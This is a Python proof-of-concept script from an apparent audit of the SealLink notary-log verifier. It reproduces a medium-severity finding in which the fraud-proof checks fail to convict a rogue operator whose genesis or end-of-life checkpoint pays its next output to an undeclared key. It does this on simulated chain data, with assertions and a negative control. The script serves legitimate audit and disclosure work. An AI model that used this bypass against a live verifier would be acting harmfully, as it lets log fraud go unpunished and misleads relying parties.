#!/usr/bin/env python3
"""PoC M-01 [MEDIUM]: Residual Mode 4 `invalid_checkpoint_chain` Dead Zone on Genesis `seq == 1`
(`next_log_policy` Mismatch on `vout 1`) and EOL Terminal Non-P2A `vout 1`.

Target: SealLink v1.0.0-draft.21 @ commit bd4e015af0be5502baa41aeaeeb1e22023d1cf54
Root Cause:
  tools/seallink_verifier.py:11692, :11785-11793, :11803-11816, :11836-11854

D21-FIX-03 closed the Mode 4 `cp_next_raw_hex` dead zone for `seq >= 2` non-EOL checkpoints,
checking `vout 1` against `next_log_policy` / `handover_next_policy` at lines 11785-11792.
HOWEVER, TWO Mode 4 dead zones remain unconvictable:
  (A) Genesis `seq == 1` `vout 1` mismatch:
      A rogue operator commits a schema-valid genesis `cp_1` declaring `next_log_policy = K_declared`,
      while `cp_1_tx.vout[1]` actually pays to rogue `K_rogue != K_declared`, and then advances to
      `cp_2` spending `(cp_1_tx, 1)` signed by `K_rogue`:
        - Cold verifier `verify_log_checkpoint(cp_2)` ADMITs `cp_2` cleanly!
        - Structured Mode 4 on `cp_1` (lines 11797-11816) NEVER checks `cp_1_tx.vout[1]` against
          `cp_1.next_log_policy` -> returns `REFUSE CHAIN_FRAME_INVALID`!
        - Raw-hex Mode 4 (`cp_prev=cp_1, cp_next_raw_hex=cp_2`) fails at line 11692 because
          `prev_v1_out != compile(cp_1.next_log_policy)` -> ALSO returns `REFUSE CHAIN_FRAME_INVALID`!
        - Neither Mode 4 path can convict the rogue genesis `cp_1`!
  (B) EOL Terminal (`terminal == True`, no `handover_next_policy`) non-P2A `vout 1`:
      A rogue operator commits an EOL terminal `cp_2` whose `vout 1` is a spendable rogue P2WPKH
      (instead of P2A `51024e73`). Neither structured Mode 4 (lines 11836-11854) nor raw-hex Mode 4
      (lines 11785-11793, which leaves `vout1_lawful = True` when `terminal=True` and
      `"handover_next_policy" not in np_r`) checks P2A -> BOTH return `REFUSE CHAIN_FRAME_INVALID`!

Runs with strict Draft 2020-12 JSON Schema validation (`enforce_schemas=True, require_jsonschema=True`).
Includes explicit POSITIVE EXPLOIT ASSERTIONS (Parts A & B) and NEGATIVE CONTROL (mismatched `vout 1`
on non-EOL `seq == 2` IS properly convicted via Mode 4 `cp_next_raw_hex`).
"""
from __future__ import annotations

import hashlib
import json
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import ChainView, FencedJournal, Tier1Verifier

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
CHAIN_SCOPE = ("main", GENESIS)
DUMMY_DER = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"


def h32(label: str) -> str:
    return hashlib.sha256(label.encode("utf-8")).hexdigest()


def bh(height: int) -> str:
    return h32(f"blk-{height}")


def kp(label: str) -> dict[str, Any]:
    sk = hashlib.sha256(f"sk:{label}".encode("utf-8")).digest()
    cpk = sl.compressed_pubkey(sk)
    xonly = sl.xonly_pubkey(sk)
    owner_pol = {"kind": "key", "pk": cpk}
    spk = sl.compile_script_policy(owner_pol)[0].hex()
    return {"sk": sk, "cpk": cpk, "xonly": xonly, "owner_pol": owner_pol, "spk": spk, "role_pol": {"m": 1, "pks": [xonly]}}


def sign_env(payload: dict[str, Any], k: dict[str, Any]) -> dict[str, Any]:
    sig = sl.schnorr_sign(sl.signing_digest(payload), k["sk"])
    return {"payload": payload, "signatures": {"policy": k["role_pol"], "sigs": [{"pk": k["xonly"], "sig": sig}]}}


def build_base_chain() -> tuple[dict[str, Any], dict[str, Any]]:
    tip_h = 750000
    now = 1770000000
    blocks = {bh(h): h for h in range(748000, tip_h + 1)}
    block_times = {str(h): now - (tip_h - h) * 600 for h in range(748000, tip_h + 1)}
    tip_hash = bh(tip_h)

    k_own = kp("log-owner")
    k_role = kp("log-role")
    k_fund = kp("fund")

    fund_txid = h32("fund")
    w_in = {"prev_txid": fund_txid, "prev_vout": 0, "witness": [DUMMY_DER, k_fund["cpk"]]}

    def mk_tx(txid: str, h: int, outs: list[dict[str, Any]], inputs: list[dict[str, Any]] | None = None, version: int = 2) -> dict[str, Any]:
        return {
            "txid": txid,
            "version": version,
            "confirmed_height": h,
            "block_hash": bh(h),
            "block_time": block_times[str(h)],
            "confirmations": tip_h - h + 1,
            "inputs": inputs if inputs is not None else [w_in],
            "outputs": {str(o["vout"]): o for o in outs},
        }

    reg_txid = h32("notary-reg")
    reg_op = {"txid": reg_txid, "vout": 0}
    val = {"link": {"notary": k_role["xonly"]}}
    val_b = json.dumps(val, separators=(",", ":"), sort_keys=True).encode()
    out_reg = sl.encode_name_output("NAME_FIRSTUPDATE", bytes.fromhex(k_own["spk"]), name=b"id/logop", rand=b"\x07" * 20, value=val_b).hex()

    txs = {
        fund_txid: mk_tx(fund_txid, 748000, [{"vout": 0, "value_sat": 1000000, "script_pubkey_hex": k_fund["spk"]}], inputs=[]),
        reg_txid: mk_tx(reg_txid, 748100, [{"vout": 0, "value_sat": 1000, "script_pubkey_hex": out_reg}], version=0x7100),
    }

    cv_raw = {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": tip_hash,
        "tip_header_time": now,
        "tip_first_sight": now,
        "clock_watermark": now - 600,
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "now": now,
        "observed_at": now,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": tip_hash},
            "end": {"height": tip_h, "hash": tip_hash},
        },
        "comparison_peers": [{"peer": "p1", "healthy": True, "height": tip_h, "hash_at_tip": tip_hash}],
        "blocks": blocks,
        "block_times": block_times,
        "txs": txs,
        "names": {
            "id/logop": {
                "name": "id/logop",
                "registration": reg_op,
                "owner_policy": k_own["owner_pol"],
                "expires_in": 35000,
                "history_truncated": False,
                "updates": [
                    {
                        "op": "NAME_FIRSTUPDATE",
                        "txid": reg_txid,
                        "vout": 0,
                        "confirmed_height": 748100,
                        "block_hash": bh(748100),
                        "output_script_hex": out_reg,
                        "owner_policy": k_own["owner_pol"],
                        "firstupdate_self_funded": True,
                    }
                ],
            }
        },
    }
    meta = {
        "mk_tx": mk_tx,
        "k_own": k_own,
        "k_role": k_role,
        "reg_op": reg_op,
        "issuer": {"name": "id/logop", "registration": reg_op, "owner_policy": k_own["owner_pol"], "role_policy": k_role["role_pol"]},
    }
    return cv_raw, meta


def main() -> None:
    v = Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS, enforce_schemas=True, require_jsonschema=True)

    # =========================================================================
    # PART A [EXPLOIT]: Genesis seq==1 declares next_log_policy=K_decl, but
    #                   vout 1 pays to K_rogue != K_decl; cp_2 spends (cp1, 1).
    # =========================================================================
    cv_a, ma = build_base_chain()
    mk_tx = ma["mk_tx"]
    k_g0, k_decl, k_rogue, k_s2 = kp("a-g0"), kp("a-decl"), kp("a-rogue"), kp("a-s2")
    gen_tx = h32("a-gen")
    gen_op = {"txid": gen_tx, "vout": 0}
    cv_a["txs"][gen_tx] = mk_tx(gen_tx, 749000, [{"vout": 0, "value_sat": 1000, "script_pubkey_hex": k_g0["spk"]}])
    lid_a = sl.compute_log_id("main", GENESIS, "notary", "id/logop", ma["reg_op"], gen_op)

    cp1_p = {
        "type": "seallink-log-checkpoint/1",
        "network": "main",
        "genesis": GENESIS,
        "log_id": lid_a,
        "role": "notary",
        "issuer": ma["issuer"],
        "genesis_seal_outpoint": gen_op,
        "prev_log_outpoint": gen_op,
        "seq": 1,
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "next_log_vout": 1,
        "next_log_policy": k_decl["owner_pol"],  # Declared policy = K_decl!
        "terminal": False,
    }
    cp1_env = sign_env(cp1_p, ma["k_role"])
    cp1_sid = sl.checkpoint_state_id(cp1_p)
    cp1_tx = h32("a-cp1")
    cv_a["txs"][cp1_tx] = mk_tx(
        cp1_tx,
        749100,
        [
            {"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp1_env)).hex()},
            {"vout": 1, "value_sat": 1000, "script_pubkey_hex": k_rogue["spk"]},  # MISMATCHED: pays to K_rogue!
        ],
        inputs=[{"prev_txid": gen_tx, "prev_vout": 0, "witness": [DUMMY_DER, k_g0["cpk"]]}],
    )
    cp2_p = {
        "type": "seallink-log-checkpoint/1",
        "network": "main",
        "genesis": GENESIS,
        "log_id": lid_a,
        "role": "notary",
        "issuer": ma["issuer"],
        "genesis_seal_outpoint": gen_op,
        "prev_log_outpoint": {"txid": cp1_tx, "vout": 1},
        "prev_checkpoint_id": cp1_sid,
        "seq": 2,
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "checkpoints_root": sl.ckpt_leaf(1, cp1_sid).hex(),
        "next_log_vout": 1,
        "next_log_policy": k_s2["owner_pol"],
        "terminal": False,
    }
    cp2_env = sign_env(cp2_p, ma["k_role"])
    cp2_tx = h32("a-cp2")
    cv_a["txs"][cp2_tx] = mk_tx(
        cp2_tx,
        749105,
        [
            {"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp2_env)).hex()},
            {"vout": 1, "value_sat": 1000, "script_pubkey_hex": k_s2["spk"]},
        ],
        inputs=[{"prev_txid": cp1_tx, "prev_vout": 1, "witness": [DUMMY_DER, k_rogue["cpk"]]}],
    )
    cv_a["txs"][gen_tx]["outputs"]["0"]["spent_by_txid"] = cp1_tx
    cv_a["txs"][cp1_tx]["outputs"]["1"]["spent_by_txid"] = cp2_tx
    ch_a = ChainView(cv_a)

    # 1. Cold verifier ADMITs cp_2 despite genesis cp_1's next_log_policy mismatch!
    r_cp2 = v.verify_log_checkpoint(cp2_env, cp2_tx, ch_a)
    # 2. Structured Mode 4 on genesis cp_1 fails REFUSE CHAIN_FRAME_INVALID!
    f_a_struct = {
        "type": "seallink-log-fraud/1",
        "network": "main",
        "genesis": GENESIS,
        "role": "notary",
        "log_id": lid_a,
        "genesis_seal_outpoint": gen_op,
        "fraud_mode": "invalid_checkpoint_chain",
        "cp_next": cp1_env,
        "cp_next_txid": cp1_tx,
    }
    r_a_struct = v.verify_log_fraud(f_a_struct, ch_a, journal=FencedJournal(h32("j-a1"), write_token=1, chain_scope=CHAIN_SCOPE))
    # 3. Raw-hex Mode 4 (cp_prev=cp_1, cp_next_raw_hex=cp_2) ALSO fails REFUSE CHAIN_FRAME_INVALID!
    f_a_raw = {
        "type": "seallink-log-fraud/1",
        "network": "main",
        "genesis": GENESIS,
        "role": "notary",
        "log_id": lid_a,
        "genesis_seal_outpoint": gen_op,
        "fraud_mode": "invalid_checkpoint_chain",
        "cp_prev": cp1_env,
        "cp_prev_txid": cp1_tx,
        "cp_next_txid": cp2_tx,
        "cp_next_raw_hex": sl.jcs_encode(cp2_env).hex(),
    }
    r_a_raw = v.verify_log_fraud(f_a_raw, ch_a, journal=FencedJournal(h32("j-a2"), write_token=1, chain_scope=CHAIN_SCOPE))
    print(f"[EXPLOIT A: seq==1 vout1 mismatch] cp_2 live={r_cp2.verdict} | Mode4 struct(cp_1)={r_a_struct.verdict}/{r_a_struct.refusal_code} | Mode4 raw(cp_1->cp_2)={r_a_raw.verdict}/{r_a_raw.refusal_code}")
    assert r_cp2.verdict == "ADMIT"
    assert r_a_struct.verdict == "REFUSE" and r_a_struct.refusal_code == "CHAIN_FRAME_INVALID"
    assert r_a_raw.verdict == "REFUSE" and r_a_raw.refusal_code == "CHAIN_FRAME_INVALID"

    # =========================================================================
    # PART B [EXPLOIT]: EOL terminal cp_2 (terminal=True, no handover_next_policy)
    #                   carries a spendable non-P2A rogue P2WPKH on vout 1.
    #                   BOTH structured AND raw-hex Mode 4 fail CHAIN_FRAME_INVALID!
    # =========================================================================
    cv_b, mb = build_base_chain()
    mk_tx_b = mb["mk_tx"]
    k_bg0, k_bs1, k_brogue = kp("b-g0"), kp("b-s1"), kp("b-rogue")
    bgen_tx = h32("b-gen")
    bgen_op = {"txid": bgen_tx, "vout": 0}
    cv_b["txs"][bgen_tx] = mk_tx_b(bgen_tx, 749000, [{"vout": 0, "value_sat": 1000, "script_pubkey_hex": k_bg0["spk"]}])
    lid_b = sl.compute_log_id("main", GENESIS, "notary", "id/logop", mb["reg_op"], bgen_op)

    bcp1_p = {
        "type": "seallink-log-checkpoint/1",
        "network": "main",
        "genesis": GENESIS,
        "log_id": lid_b,
        "role": "notary",
        "issuer": mb["issuer"],
        "genesis_seal_outpoint": bgen_op,
        "prev_log_outpoint": bgen_op,
        "seq": 1,
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "next_log_vout": 1,
        "next_log_policy": k_bs1["owner_pol"],
        "terminal": False,
    }
    bcp1_env = sign_env(bcp1_p, mb["k_role"])
    bcp1_sid = sl.checkpoint_state_id(bcp1_p)
    bcp1_tx = h32("b-cp1")
    cv_b["txs"][bcp1_tx] = mk_tx_b(
        bcp1_tx,
        749100,
        [
            {"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(bcp1_env)).hex()},
            {"vout": 1, "value_sat": 1000, "script_pubkey_hex": k_bs1["spk"]},
        ],
        inputs=[{"prev_txid": bgen_tx, "prev_vout": 0, "witness": [DUMMY_DER, k_bg0["cpk"]]}],
    )
    # EOL terminal cp_2 (no handover_next_policy) with spendable non-P2A rogue P2WPKH on vout 1!
    bcp2_p = {
        "type": "seallink-log-checkpoint/1",
        "network": "main",
        "genesis": GENESIS,
        "log_id": lid_b,
        "role": "notary",
        "issuer": mb["issuer"],
        "genesis_seal_outpoint": bgen_op,
        "prev_log_outpoint": {"txid": bcp1_tx, "vout": 1},
        "prev_checkpoint_id": bcp1_sid,
        "seq": 2,
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "checkpoints_root": sl.ckpt_leaf(1, bcp1_sid).hex(),
        "terminal": True,
    }
    bcp2_env = sign_env(bcp2_p, mb["k_role"])
    bcp2_tx = h32("b-cp2-eol")
    cv_b["txs"][bcp2_tx] = mk_tx_b(
        bcp2_tx,
        749105,
        [
            {"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(bcp2_env)).hex()},
            {"vout": 1, "value_sat": 1000, "script_pubkey_hex": k_brogue["spk"]},  # NOT P2A (51024e73)!
        ],
        inputs=[{"prev_txid": bcp1_tx, "prev_vout": 1, "witness": [DUMMY_DER, k_bs1["cpk"]]}],
    )
    cv_b["txs"][bgen_tx]["outputs"]["0"]["spent_by_txid"] = bcp1_tx
    cv_b["txs"][bcp1_tx]["outputs"]["1"]["spent_by_txid"] = bcp2_tx
    ch_b = ChainView(cv_b)

    f_b_struct = {
        "type": "seallink-log-fraud/1",
        "network": "main",
        "genesis": GENESIS,
        "role": "notary",
        "log_id": lid_b,
        "genesis_seal_outpoint": bgen_op,
        "fraud_mode": "invalid_checkpoint_chain",
        "cp_prev": bcp1_env,
        "cp_prev_txid": bcp1_tx,
        "cp_next": bcp2_env,
        "cp_next_txid": bcp2_tx,
    }
    f_b_raw = {
        "type": "seallink-log-fraud/1",
        "network": "main",
        "genesis": GENESIS,
        "role": "notary",
        "log_id": lid_b,
        "genesis_seal_outpoint": bgen_op,
        "fraud_mode": "invalid_checkpoint_chain",
        "cp_prev": bcp1_env,
        "cp_prev_txid": bcp1_tx,
        "cp_next_txid": bcp2_tx,
        "cp_next_raw_hex": sl.jcs_encode(bcp2_env).hex(),
    }
    r_b_struct = v.verify_log_fraud(f_b_struct, ch_b, journal=FencedJournal(h32("j-b1"), write_token=1, chain_scope=CHAIN_SCOPE))
    r_b_raw = v.verify_log_fraud(f_b_raw, ch_b, journal=FencedJournal(h32("j-b2"), write_token=1, chain_scope=CHAIN_SCOPE))
    print(f"[EXPLOIT B: EOL non-P2A vout1]     Mode4 struct(cp_1->eol)={r_b_struct.verdict}/{r_b_struct.refusal_code} | Mode4 raw(cp_1->eol)={r_b_raw.verdict}/{r_b_raw.refusal_code}")
    assert r_b_struct.verdict == "REFUSE" and r_b_struct.refusal_code == "CHAIN_FRAME_INVALID"
    assert r_b_raw.verdict == "REFUSE" and r_b_raw.refusal_code == "CHAIN_FRAME_INVALID"

    # =========================================================================
    # NEGATIVE CONTROL: When non-EOL seq==2 mismatches vout 1 (cp_1 honest),
    #                   Mode 4 cp_next_raw_hex properly convicts (ADMIT)!
    # =========================================================================
    cv_c, mc = build_base_chain()
    mk_tx_c = mc["mk_tx"]
    k_cg0, k_cs1, k_cdecl, k_crogue = kp("c-g0"), kp("c-s1"), kp("c-decl"), kp("c-rogue")
    cgen_tx = h32("c-gen")
    cgen_op = {"txid": cgen_tx, "vout": 0}
    cv_c["txs"][cgen_tx] = mk_tx_c(cgen_tx, 749000, [{"vout": 0, "value_sat": 1000, "script_pubkey_hex": k_cg0["spk"]}])
    lid_c = sl.compute_log_id("main", GENESIS, "notary", "id/logop", mc["reg_op"], cgen_op)

    ccp1_p = {
        "type": "seallink-log-checkpoint/1",
        "network": "main",
        "genesis": GENESIS,
        "log_id": lid_c,
        "role": "notary",
        "issuer": mc["issuer"],
        "genesis_seal_outpoint": cgen_op,
        "prev_log_outpoint": cgen_op,
        "seq": 1,
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "next_log_vout": 1,
        "next_log_policy": k_cs1["owner_pol"],
        "terminal": False,
    }
    ccp1_env = sign_env(ccp1_p, mc["k_role"])
    ccp1_sid = sl.checkpoint_state_id(ccp1_p)
    ccp1_tx = h32("c-cp1")
    cv_c["txs"][ccp1_tx] = mk_tx_c(
        ccp1_tx,
        749100,
        [
            {"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(ccp1_env)).hex()},
            {"vout": 1, "value_sat": 1000, "script_pubkey_hex": k_cs1["spk"]},  # Honest cp_1!
        ],
        inputs=[{"prev_txid": cgen_tx, "prev_vout": 0, "witness": [DUMMY_DER, k_cg0["cpk"]]}],
    )
    ccp2_p = {
        "type": "seallink-log-checkpoint/1",
        "network": "main",
        "genesis": GENESIS,
        "log_id": lid_c,
        "role": "notary",
        "issuer": mc["issuer"],
        "genesis_seal_outpoint": cgen_op,
        "prev_log_outpoint": {"txid": ccp1_tx, "vout": 1},
        "prev_checkpoint_id": ccp1_sid,
        "seq": 2,
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "checkpoints_root": sl.ckpt_leaf(1, ccp1_sid).hex(),
        "next_log_vout": 1,
        "next_log_policy": k_cdecl["owner_pol"],
        "terminal": False,
    }
    ccp2_env = sign_env(ccp2_p, mc["k_role"])
    ccp2_tx = h32("c-cp2-badv1")
    cv_c["txs"][ccp2_tx] = mk_tx_c(
        ccp2_tx,
        749105,
        [
            {"vout": 0, "value_sat": 0, "script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(ccp2_env)).hex()},
            {"vout": 1, "value_sat": 1000, "script_pubkey_hex": k_crogue["spk"]},  # Mismatch on seq==2!
        ],
        inputs=[{"prev_txid": ccp1_tx, "prev_vout": 1, "witness": [DUMMY_DER, k_cs1["cpk"]]}],
    )
    cv_c["txs"][cgen_tx]["outputs"]["0"]["spent_by_txid"] = ccp1_tx
    cv_c["txs"][ccp1_tx]["outputs"]["1"]["spent_by_txid"] = ccp2_tx
    ch_c = ChainView(cv_c)

    j_neg = FencedJournal(h32("j-neg"), write_token=1, chain_scope=CHAIN_SCOPE)
    f_neg = {
        "type": "seallink-log-fraud/1",
        "network": "main",
        "genesis": GENESIS,
        "role": "notary",
        "log_id": lid_c,
        "genesis_seal_outpoint": cgen_op,
        "fraud_mode": "invalid_checkpoint_chain",
        "cp_prev": ccp1_env,
        "cp_prev_txid": ccp1_tx,
        "cp_next_txid": ccp2_tx,
        "cp_next_raw_hex": sl.jcs_encode(ccp2_env).hex(),
    }
    r_neg = v.verify_log_fraud(f_neg, ch_c, journal=j_neg)
    print(f"[NEGATIVE CONTROL: seq==2 mismatch] Mode4 raw(cp_1->cp_2)={r_neg.verdict}/{r_neg.refusal_code} | fraud_proven={r_neg.details.get('fraud_proven')} | closures={len(j_neg.closures)}")
    assert r_neg.verdict == "ADMIT" and r_neg.details.get("fraud_proven") is True and len(j_neg.closures) == 1
    print("M-01 REPRODUCED SUCCESSFULLY.")


if __name__ == "__main__":
    main()
